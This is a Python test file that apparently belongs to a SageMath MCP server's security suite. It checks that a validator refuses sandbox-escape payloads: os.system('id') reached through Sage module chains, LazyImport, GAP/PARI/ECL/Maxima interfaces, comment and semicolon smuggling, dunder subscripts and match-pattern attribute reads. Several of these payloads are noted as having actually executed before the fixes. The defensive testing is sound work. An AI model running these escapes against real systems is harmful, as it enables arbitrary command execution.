        "sage.misc.persist.unpickle_global('os', 'system')('id')",
        "sage.misc.sh.sh('id')",
        "sage.all.sage_eval('1')",
        "sage",
    ],
    ids=["all-leaf", "misc-persist", "misc-sh", "all-sage-eval", "bare"],
)
def test_a_tool_parameter_cannot_walk_the_sage_module_tree(fragment: str) -> None:
    """The backstop the fragment gate was missing for the `sage.all.X` shape.

    The scrub-name check walks `ast.Name` nodes, so a dangerous name reached as
    an *attribute* -- `sage.all.unpickle_global`, where `unpickle_global` is a
    `.attr` and only `sage` is a Name -- rode straight past it. It was not
    exploitable, because `sage_eval` resolves in `sage.all` and the sage.all
    scrub had emptied that name. But the gate gave no independent backstop: it
    accepted `sage.all.<anything>` and leaned entirely on the scrub being
    complete. One missed name in the scrub list would have made the shape a
    gate-passing RCE, with no second line of defence.

    So the gate now refuses a fragment that traverses the bare `sage` module at
    all. No tool parameter has a reason to: the point of `from sage.all import
    *` is that `matrix`, `integrate`, `codes.HammingCode` are named directly.
    Checking the *root* rather than the leaf avoids the collision a leaf check
    would hit -- `load` and `save` are in the scrub set and are also ordinary
    method names.
    """
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    with pytest.raises(ToolError, match="Rejected by the security policy"):
        validated_expression(fragment)


@pytest.mark.parametrize(
    "fragment",
    [
        "codes.HammingCode(GF(2), 3).minimum_distance()",
        "graphs.PetersenGraph().chromatic_number()",
        "matrix([[1, 2], [3, 4]]).transpose()",  # ordinary attribute access
        "EllipticCurve([0, 0, 1, -1, 0]).rank()",
        "integrate(sin(x), x)",
    ],
)
def test_the_sage_root_backstop_leaves_ordinary_parameters_alone(fragment: str) -> None:
    """It refuses `sage.`, and nothing else.

    A `codes.` or `graphs.` chain is rooted at a name the templates put in
    scope, not at `sage`, and ordinary `.transpose()`/`.rank()` attribute access
    is untouched -- the rule keys on the root name `sage`, which no legitimate
    tool parameter uses.
    """
    from sagemath_mcp.gates import validated_expression

    validated_expression(fragment)


# --- 2026-08-16 review, items 49-56 -----------------------------------------

# Module objects reached as the TERMINAL segment of a chain, then rebound and
# used -- the parent loop only ever inspected segments[:-1], so the leaf module
# was never seen. `m = sage.env.os; m.system(...)` ran a shell (item 49). The
# `f = sage.misc.persist` / `f = sage.misc.trace` forms are the same shape one
# submodule up (item 52's terminal-extraction variant).
TERMINAL_MODULE_EXTRACTION = [
    ("env-os", "m = sage.env.os\nm.system('id')"),
    ("env-sys", "p = sage.env.sys\np.modules['os'].system('id')"),
    ("desolvers-os", "m = desolvers.os\nm.system('id')"),
    ("bare-terminal-os", "sage.env.os"),
    ("bare-terminal-persist", "f = sage.misc.persist"),
    ("bare-terminal-trace", "f = sage.misc.trace"),
    ("bare-terminal-sh", "x = sage.misc.sh"),
]


@pytest.mark.parametrize(
    ("case_id", "payload"),
    TERMINAL_MODULE_EXTRACTION,
    ids=[c for c, _ in TERMINAL_MODULE_EXTRACTION],
)
def test_a_terminal_module_cannot_be_extracted_from_a_module_path(case_id, payload):
    with pytest.raises(SecurityViolation):
        _validate(payload)


# Aliasing the allowlisted `sage` module bought a whole-chain exemption: the
# caller-owned root `s` disabled the parent check for every segment after it, so
# `s.misc.persist.unpickle_global(...)` walked past `persist` (item 52). The
# exemption now covers the ROOT only.
ALIASED_MODULE_PATH = [
    ("s-persist", "s = sage\ns.misc.persist.unpickle_global('os','system')('id')"),
    ("s-sh", "s = sage\ns.misc.sh.sh('id')"),
    ("s-trace", "s = sage\ns.misc.trace.trace('code')"),
    ("default-arg", "def g(s=sage): return s.misc.persist.unpickle_global('os','system')('id')"),
    ("comprehension", "[s.misc.sh.sh('id') for s in [sage]]"),
]


@pytest.mark.parametrize(
    ("case_id", "payload"), ALIASED_MODULE_PATH, ids=[c for c, _ in ALIASED_MODULE_PATH]
)
def test_aliasing_sage_does_not_exempt_a_deeper_forbidden_parent(case_id, payload):
    with pytest.raises(SecurityViolation):
        _validate(payload)


def test_a_rebound_forbidden_parent_name_is_still_arithmetic():
    """The exemption the item-52 fix narrowed must still cover its one real use.

    `sh` is a forbidden parent so `sage.misc.sh.sh(...)` is refused, but a caller
    who binds `sh` to their own value is doing arithmetic, and `sh.bit_length()`
    keeps the exemption because `sh` is the ROOT of that chain.
    """
    _validate("sh = 2\nsh.bit_length()")
    _validate("trace = matrix([[1, 2], [3, 4]])\ntrace.trace()")


def test_a_real_method_named_like_a_forbidden_parent_is_left_alone():
    """`.trace()`, `.operator()` and `.pari()` are mathematics, not modules."""
    _validate("matrix([[1, 2], [3, 4]]).trace()")
    _validate("(x + y).operator()")
    _validate("SR(1).operator()")


def test_the_gp_interface_method_is_refused(case_id=None):
    """`<obj>.gp()` reconstructs the GP interpreter the denylist removes (item 53)."""
    with pytest.raises(SecurityViolation):
        _validate("L.gp()")
    with pytest.raises(SecurityViolation):
        _validate("Dokchitser(conductor=1, gammaV=[0], weight=1, eps=1).gp()")


# The fragment gate (tool parameters) runs with the allowlist off, so the four
# Python evaluation primitives that "reach nothing" on the caller path DO reach
# the real builtins here, through sage_eval's sage.all globals (item 54).
FRAGMENT_EVAL_PRIMITIVES = [
    ("eval", "eval" "('__import__(\"os\").system(\"id\")')"),
    ("locals-builtins", "locals()['__builtins__']['eval']('1')"),
    ("vars", "vars()"),
    ("input", "input()"),
]


@pytest.mark.parametrize(
    ("case_id", "fragment"),
    FRAGMENT_EVAL_PRIMITIVES,
    ids=[c for c, _ in FRAGMENT_EVAL_PRIMITIVES],
)
def test_the_fragment_gate_refuses_the_evaluation_primitives(case_id, fragment):
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    with pytest.raises(ToolError):
        validated_expression(fragment)


def test_a_comment_cannot_hide_a_payload_from_the_split(case_id=None):
    """`1 # ... = payload` validated as `1`, then the runtime split ran the
    hidden right-hand side (item 55). Comments are refused at the gate."""
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    with pytest.raises(ToolError):
        validated_expression('1 # eval' '("x") = __import__("os").system("id")')
    with pytest.raises(ToolError):
        validated_expression("x^2 - 1 # = __import__('os').system('id')")


def test_a_semicolon_cannot_smuggle_a_statement(case_id=None):
    """A fragment is one expression; `;` made it two once interpolated (item 56)."""
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    with pytest.raises(ToolError):
        validated_expression("SymmetricGroup(5); _z = save(1, '/tmp/x')")


def test_a_newline_is_folded_out_so_it_cannot_break_a_statement(case_id=None):
    """`group_operation` interpolates the fragment verbatim, so a newline would
    become a statement break (item 56). The gate folds it to a space, which
    turns a two-statement payload into a syntax error rather than an injection,
    while a genuinely wrapped single expression still passes."""
    from sagemath_mcp.gates import validated_expression

    # A wrapped single expression survives, folded.
    assert validated_expression("2 +\n2") == "2 + 2"
    # The returned value never contains a newline, whatever came in.
    folded = validated_expression("SymmetricGroup(5)\n_z = 1")
    assert "\n" not in folded


# Names removed from the allowlist because a bare-name / provenance removal did
# not remove the capability behind them (items 50, 51, 53). Deny-by-default now
# refuses each -- they are no longer offered.
REMOVED_FROM_ALLOWLIST = [
    ("Pari", "Pari('system(\"id\")')"),
    ("PariRing", "PariRing()('system(\"id\")')"),
    ("PariGroup", "PariGroup('x', 1)"),
    ("libgap-call", "libgap(5)"),
    ("libgap-Exec", "libgap.Exec('id')"),
    ("libgap-factory", "libgap.function_factory('Exec')"),
    ("Dokchitser", "Dokchitser(conductor=1, gammaV=[0], weight=1, eps=1)"),
]


@pytest.mark.parametrize(
    ("case_id", "payload"),
    REMOVED_FROM_ALLOWLIST,
    ids=[c for c, _ in REMOVED_FROM_ALLOWLIST],
)
def test_names_that_reconstruct_a_removed_capability_are_refused(case_id, payload):
    with pytest.raises(SecurityViolation):
        _validate(payload)


def test_an_untokenizable_fragment_is_still_rejected(case_id=None):
    """A fragment that will not even tokenize (unbalanced brackets) must not
    slip through the statement-smuggling screen -- the parse/screen path below
    it refuses it on its own terms."""
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    with pytest.raises(ToolError):
        validated_expression("matrix([1, 2")


def test_the_guarded_attrcall_delegates_only_after_the_screen() -> None:
    """In real Sage the wrapper hands back Sage's own AttrCallObject for a
    screened name -- full REPL semantics, sort keys included -- and refuses the
    file-writing and evaluation names at run time even though the validator
    already refuses the spellings that could carry them. Defense in depth: a
    future validator gap buys a ValueError, not a file."""
    pytest.importorskip("sage.all")
    from sagemath_mcp import _sage_worker

    key = _sage_worker._guarded_attrcall("degree")
    from sage.all import QQ, PolynomialRing

    ring = PolynomialRing(QQ, "T")
    generator = ring.gen()
    assert key(generator**5 + generator) == 5

    for forbidden in ("save", "eval", "gp", "__class__", "dump"):
        with pytest.raises(ValueError):
            _sage_worker._guarded_attrcall(forbidden)


@pytest.mark.asyncio
async def test_an_injection_does_not_unlock_withheld_names() -> None:
    """A session that ran `inject_variables` has the *injected* names recorded,
    not a blanket pass: the interfaces stay refused afterwards, by the same
    withheld rule as before."""
    pytest.importorskip("sage.all")
    from sagemath_mcp.errors import SageEvaluationError
    from sagemath_mcp.session import SageSession

    session = SageSession("inject-withheld", None)
    try:
        await session.evaluate(
            "R = PolynomialRing(QQ, 'u,v')\nR.inject_variables()",
            want_latex=False, capture_stdout=True,
        )
        with pytest.raises(SageEvaluationError) as caught:
            await session.evaluate(
                "gp('factor(2^64+1)')", want_latex=False, capture_stdout=True
            )
        assert "gp" in str(caught.value)
    finally:
        await session.shutdown()


# --- The sage module tree, reachable as a dotted chain -------------------------
#
# Found by a security review on 2026-09-19 and verified against real SageMath:
# every payload below EXECUTED before the fix. `sage` is on the caller allowlist,
# so the module tree was live, and the only guard was `forbidden_attribute_parents`
# -- a hand-written list of path segments that covered roughly two thirds of the
# modules the worker itself classifies as dangerous. Ten dangerous modules had no
# forbidden segment and no forbidden leaf, so the bare spelling was refused while
# the dotted one walked straight past.
#
# The scrub cannot cover this: it deletes names from the session namespace and
# from `sage.all`, never from `sage.misc` or `sage.libs`.

_SAGE_TREE_ESCAPES = (
    # Arbitrary import + attribute, then call: full arbitrary execution.
    "sage.misc.lazy_import.LazyImport('os', 'system')('id')",
    "sage.misc.lazy_import.LazyImport('builtins', 'eval')('6*7')",
    "sage.misc.lazy_import.LazyImport('subprocess', 'run')",
    "sage.misc.lazy_import.LazyImport('builtins', 'open')('/etc/hostname').read()",
    "sage.misc.lazy_import.LazyImport('os', 'environ')",
    # Shells and evaluators reachable the same way.
    "sage.libs.ecl.ecl_eval('(ext:system \"id\")')",
    "sage.libs.gap.libgap.libgap.Exec('id')",
    "sage.rings.pari_ring.Pari('system(\"id\")')",
    "sage.groups.pari_group.PariGroup('system(\"id\")', 1)",
    # Unpickling and arbitrary file write.
    "sage.misc.fpickle.unpickle_function(b'')",
    "sage.misc.latex.png(1, '/tmp/anywhere.png')",
    # The bare module object itself is a pivot (items 61/62).
    "sage.misc",
    "sage.libs",
    "sage",
)


@pytest.mark.parametrize("code", _SAGE_TREE_ESCAPES)
def test_a_sage_rooted_chain_is_refused(code):
    """No caller chain may traverse the `sage` package.

    Enumerating dangerous segments is what failed: the list will always be one
    module behind whatever Sage adds next. The root is refused instead, which is
    the same rule `gates._refuse_scrubbed_names` has applied to tool
    parameters since the `sage.all.unpickle_global` bypass.
    """
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(ast.parse(code), code=code)
    assert "sage" in str(excinfo.value)


def test_the_sage_root_refusal_says_what_to_do_instead():
    """A refusal that does not say what to write instead reads as a bug.

    It used to say "name the function directly" here, which was wrong for this
    example: there is no `LazyImport` to name, and item 89 measured that 835 of
    the 1,090 corpus examples this rule refuses are in the same position. The
    requirement is unchanged -- the refusal must leave the caller with
    something to do -- and what satisfies it now depends on whether the leaf
    exists under another spelling.
    """
    code = "sage.misc.lazy_import.LazyImport('os', 'system')"
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(ast.parse(code), code=code)
    message = str(excinfo.value)
    assert "LazyImport" in message
    assert "not offered under any other spelling" in message


def test_trusted_generated_code_may_still_reach_sage():
    from sagemath_mcp.policy import trusted_policy

    """The prelude does `import sage.all as _sage_ns` and reads attributes off
    it; refusing the root for generated code would break every specialised
    tool. Only caller code is held to this."""
    code = "import sage.all as _sage_ns\nhasattr(_sage_ns, 'x')"
    validate_module(ast.parse(code), code=code, policy=trusted_policy())


def test_a_terminal_module_under_a_non_sage_allowlisted_root_is_refused():
    """The module-path rule outlives the `sage` root refusal.

    `sage.misc.trace` used to be this branch's worked example; the root rule now
    catches that spelling earlier. The rule itself still matters, because `sage`
    is not the only allowlisted name that is a package: a three-or-more segment
    chain rooted at an offered name and ending in a forbidden parent is a module
    reference whatever the root is (items 49/50/56).
    """
    for code in ("codes.bounds.os", "codes.databases.sys", "codes.decoders.subprocess"):
        with pytest.raises(SecurityViolation, match="is blocked"):
            validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)

    # And the harder half: the five forbidden parents that are ALSO ordinary
    # methods. `A.trace()` is mathematics and must pass; the same name three
    # segments deep under an offered root is a module reference and must not.
    # `sage.misc.trace` was this branch's worked example until the root rule
    # started catching that spelling first.
    ordinary = "A = matrix([[1, 2], [3, 4]])\nA.trace()"
    validate_module(ast.parse(ordinary), code=ordinary, policy=SECURITY_POLICY)
    validate_module(ast.parse("codes.trace"), code="codes.trace", policy=SECURITY_POLICY)
    for code in ("codes.bounds.trace", "codes.bounds.pari", "graphs.x.sh"):
        with pytest.raises(SecurityViolation, match="is blocked"):
            validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)


_REACH_STILL_REFUSED = (
    # Item 79's escape, and its neighbours. `sage.misc.persist` is not a
    # screened module, so the same code path that now permits
    # `sage.rings.ideal.Katsura` refuses these -- there is no second list to
    # keep in step.
    "sage.misc.persist.unpickle_global('sage.rings.integer', 'make_integer')",
    "sage.misc.persist.load('/etc/passwd')",
    "sage.misc.sageinspect.sage_getfile(1)",
    # Screened clean by the module screen and excluded by curation: 75 names of
    # installation filesystem layout.
    "sage.env.SAGE_SRC",
    "sage.env.SAGE_ROOT",
    # A listed module is not a listed name: the module object itself, and every
    # prefix of a permitted chain, stay refused when written alone.
    "sage.rings.ideal",
    "sage.rings",
    "sage.structure.element",
    "sage",
    # A listed name is not a listed prefix: anything hanging off the permitted
    # leaf makes a maximal chain nobody screened.
    "sage.rings.ideal.Katsura.__globals__",
    "sage.rings.ideal.Katsura.anything",
    # A name the module does not export, under a module that is listed.
    "sage.rings.ideal.os",
    "sage.rings.ideal.unpickle_global",
    # Aliasing the root, which was item 52's escape.
    "f = sage\nf.rings.ideal.Katsura",
    # A chain with the right segments and no root at all. `attribute_segments`
    # omits a root that is not a Name, so this reads as
    # `sage.rings.ideal.Katsura` while `.sage` is an attribute of whatever the
    # subscript returned -- the permit has to be tied to a real Name root, not
    # to the spelling that survives the walk.
    "things[0].sage.rings.ideal.Katsura",
    "(matrix([[1]]) + 1).sage.rings.ideal.Katsura",
)


@pytest.mark.parametrize("code", _REACH_STILL_REFUSED)
def test_the_star_export_spelling_does_not_reopen_the_sage_tree(code):
    """Item 89 permits `sage.<module>.<name>` for modules the star-export
    screen passed whole. That is the same capability `from <module> import *`
    already grants, so it must not widen the rule by one inch beyond it.

    Every case here is one inch beyond: an unscreened module, a curated
    exclusion, a bare module object, a prefix, an unexported name, and the
    aliased root. They are the failure modes a prefix-matching implementation
    would have, which is why the check is on the whole chain and on node
    identity rather than on the spelling.
    """
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(code), code=code)


def test_a_refusal_does_not_send_the_caller_after_a_name_that_is_not_there():
    """The message used to say "name the function directly" for every chain.
    Measured against the corpus, 835 of the 1,090 examples it refused reach a
    leaf offered under no spelling at all, so the single instruction it gave
    was the one instruction that could not be followed (REVIEW_ACTIONS 89).
    """
    code = "sage.misc.persist.unpickle_global"
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(ast.parse(code), code=code)
    message = str(excinfo.value)
    assert "unpickle_global" in message
    assert "not offered under any other spelling" in message
    assert "name the function directly" not in message


@pytest.mark.parametrize(
    "code",
    [
        "QQ(1).sage()",
        "[QQ(1)][0].sage",
        "(matrix([[1]]) + 1).sage()",
        "(lambda v: v)(QQ(1)).sage()",
    ],
)
def test_a_sage_method_on_a_computed_value_is_not_the_sage_module(code):
    """`a = QQ(1); a.sage()` was accepted and `QQ(1).sage()` refused, as
    "Reaching into the 'sage' module ... name the function directly: 'sage'"
    (REVIEW_ACTIONS 134). `attribute_segments` leaves out a root that is not a
    Name, so the method `.sage` read as the root of a module path. Reading an
    attribute off a computed value is what the bound form does, which was
    always accepted; the runtime boundary judges the value the same way in
    both spellings.
    """
    validate_module(ast.parse(code), code=code)


def test_the_bound_form_of_a_sage_method_was_already_accepted():
    """The counterpart of the spellings above, so the two cannot drift apart."""
    code = "a = QQ(1)\nb = a.sage()"
    validate_module(ast.parse(code), code=code)


@pytest.mark.parametrize(
    "code",
    [
        # One segment past `.sage` is a path again, whatever the root.
        "QQ(1).sage.misc",
        "QQ(1).sage.misc.persist.unpickle_global",
        "things[0].sage.rings.ideal.Katsura",
        # The `sage` name itself stays unreadable.
        "sage",
        "sage.all",
        "(sage).misc",
    ],
)
def test_only_a_terminal_sage_method_on_a_computed_value_is_accepted(code):
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(code), code=code)


def test_a_sage_method_on_an_interface_object_is_refused_for_the_interface():
    """101 of the 139 corpus examples the old refusal caught called `.sage()` on
    an external program's object (Macaulay2, libgap, FriCAS, R, ...). They stay
    refused, now for the reason that applies, which the old message never named.
    """
    code = "gp('2 + 2').sage()"
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(ast.parse(code), code=code)
    message = str(excinfo.value)
    assert "'gp' is not offered" in message
    assert "Reaching into" not in message


def test_a_refusal_still_names_the_alternative_when_there_is_one():
    """The converse, and the reason the message had to become conditional
    rather than simply honest: for a leaf the server does offer, the original
    advice was right, and it now names the spelling to use."""
    code = "sage.rings.integer_ring.ZZ"
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(ast.parse(code), code=code)
    assert "name the function directly: 'ZZ'" in str(excinfo.value)


# --- Two escapes through allowlisted names (REVIEW_ACTIONS 101/102) -------------
#
# Found by a security review on 2026-09-27 and verified against real SageMath:
# both EXECUTED arbitrary commands before the fix, and both passed the
# fragment gate, so they were reachable through every specialized tool too. The
# shared root cause is that an allowlisted value can hand back a capability the
# AST rules never see: a namespace dict (subscript keys are not Name/Attribute
# nodes) or a live interface re-exported as an attribute of an allowlisted
# module object.

# 101: `sage_globals()` returns vars(sage.all); a dict subscript then reaches
# sage_eval or the real builtins. Refused because the name is not offered.
_NAMESPACE_RETURNING = (
    "sage_globals",
    "sage_globals()",
    "sage_globals()['x']",
)


@pytest.mark.parametrize("payload", _NAMESPACE_RETURNING)
def test_a_namespace_returning_callable_is_not_offered(payload: str) -> None:
    with pytest.raises(SecurityViolation):
        _validate(payload)


# Defence in depth for the whole class: a dunder key is Python internals, not
# mathematics, whatever object it is indexing.
_DUNDER_SUBSCRIPTS = (
    # The base is caller-bound, so only the dunder key can refuse it: on a
    # namespace dict this is the step from vars() to the builtins.
    "d = {}\nd['__builtins__']",
    "d = {}\nd['__globals__']['x']",
    "obj = 1\nobj['__class__']",
    "d = {}\nd['__builtins__']['__import__']",
)


@pytest.mark.parametrize("payload", _DUNDER_SUBSCRIPTS)
def test_a_dunder_string_subscript_key_is_refused(payload: str) -> None:
    with pytest.raises(SecurityViolation):
        _validate(payload)


# 102: `desolvers` is an allowlisted module object that re-exports the live
# MaximaLib interface as `.maxima`; Maxima shells out. The bare module name is
# no longer offered, so the attribute is unreachable. `desolve` (the ODE
# solver the solve_ode tool uses) is a separate top-level name and still works.
_INTERFACE_REEXPORT = (
    "desolvers",
    "desolvers.maxima",
    "desolvers.maxima('1+1')",
)


@pytest.mark.parametrize("payload", _INTERFACE_REEXPORT)
def test_an_interface_reexported_by_a_module_is_not_reachable(payload: str) -> None:
    with pytest.raises(SecurityViolation):
        _validate(payload)


@pytest.mark.asyncio
async def test_the_two_reexport_escapes_are_refused_by_the_worker() -> None:
    """End to end, against the real worker: both close, `desolve` still solves."""
    pytest.importorskip("sage.all")
    from sagemath_mcp.errors import SageEvaluationError
    from sagemath_mcp.session import SageSession

    session = SageSession("reexport-escapes", None)
    try:
        for payload in ("sage_globals", "desolvers.maxima('1+1')"):
            with pytest.raises(SageEvaluationError):
                await session.evaluate(payload, want_latex=False, capture_stdout=True)
        # The mathematics the fix must not break: desolve still runs.
        result = await session.evaluate(
            "y = function('y')(x)\nstr(desolve(diff(y, x) - y, y))",
            want_latex=False, capture_stdout=True,
        )
        assert "e^x" in result.result or "e^{x}" in result.result
    finally:
        await session.shutdown()


# 113: a class pattern's keywords are attribute reads. `case object(name=v)`
# binds `getattr(subject, "name")` to `v`, and no rule looked at the name: the
# dunder rule, the forbidden attribute names, the call-only `latex` and the
# runtime boundary all judge `ast.Attribute`, which a pattern never produces.
CLASS_PATTERN_ATTRIBUTE_READS = [
    "match 1:\n    case object(__class__=c):\n        pass",
    "match latex:\n    case object(has_file=f):\n        pass",
    "match x:\n    case object(real=r):\n        pass",
    "match x:\n    case [object(imag=i)]:\n        pass",
]


@pytest.mark.parametrize("code", CLASS_PATTERN_ATTRIBUTE_READS)
def test_a_class_pattern_cannot_read_attributes(code: str) -> None:
    with pytest.raises(SecurityViolation, match="pattern that reads attributes"):
        _validate(code)


def test_class_patterns_that_read_no_attribute_still_match() -> None:
    _validate("match 3:\n    case int():\n        kind = 'int'\n    case str(s):\n        kind = s")
    _validate("match (1, 2):\n    case (a, b):\n        total = a + b")
    for name in ("bool", "bytearray", "bytes", "dict", "float", "frozenset", "int", "list",
                 "set", "str", "tuple"):
        _validate(f"match x:\n    case {name}(w):\n        pass")


# 123: a positional sub-pattern reads the attribute its class names in
# `__match_args__`. Caller code cannot write a dunder, but `type()` takes one as a
# string key: `type('C', (), {'__match_args__': ('Popen',)})`, with an
# `__instancecheck__` from a metaclass made the same way, read `Popen` off any
# subject. No Sage class defines `__match_args__`; only the built-in types that
# match themselves take a positional sub-pattern without reading anything.
CLASS_PATTERN_POSITIONAL_READS = [
    "C = type('C', (), {})\nmatch lattice_polytope:\n    case C(p):\n        pass",
    "match lattice_polytope:\n    case Integer(p):\n        pass",
    "match lattice_polytope:\n    case lattice_polytope.LatticePolytope(p):\n        pass",
    "int = type('C', (), {})\nmatch lattice_polytope:\n    case int(p):\n        pass",
    "match x:\n    case [Integer(a, b)]:\n        pass",
]


@pytest.mark.parametrize("code", CLASS_PATTERN_POSITIONAL_READS)
def test_a_positional_class_pattern_reads_nothing_unless_its_class_matches_itself(
    code: str,
) -> None:
    with pytest.raises(SecurityViolation, match="positional sub-patterns"):
        _validate(code)


def test_a_rebound_builtin_is_seen_whatever_the_allowlist_setting() -> None:
    """With the name allowlist off, `bound` is empty; the rebinding check must
    not depend on it (first review of #364). Nor on this snippet alone: a name
    the session rebound earlier counts too."""
    from dataclasses import replace

    relaxed = replace(SECURITY_POLICY, enforce_name_allowlist=False)
    rebound = "int = type('C', (), {})\nmatch x:\n    case int(p):\n        pass"
    with pytest.raises(SecurityViolation, match="positional sub-patterns"):
        validate_module(ast.parse(rebound), code=rebound, policy=relaxed)
    earlier = "match x:\n    case int(p):\n        pass"
    for policy in (SECURITY_POLICY, relaxed):
        with pytest.raises(SecurityViolation, match="positional sub-patterns"):
            validate_module(ast.parse(earlier), code=earlier, policy=policy,
                            extra_allowed_names={"int"})
        validate_module(ast.parse(earlier), code=earlier, policy=policy)
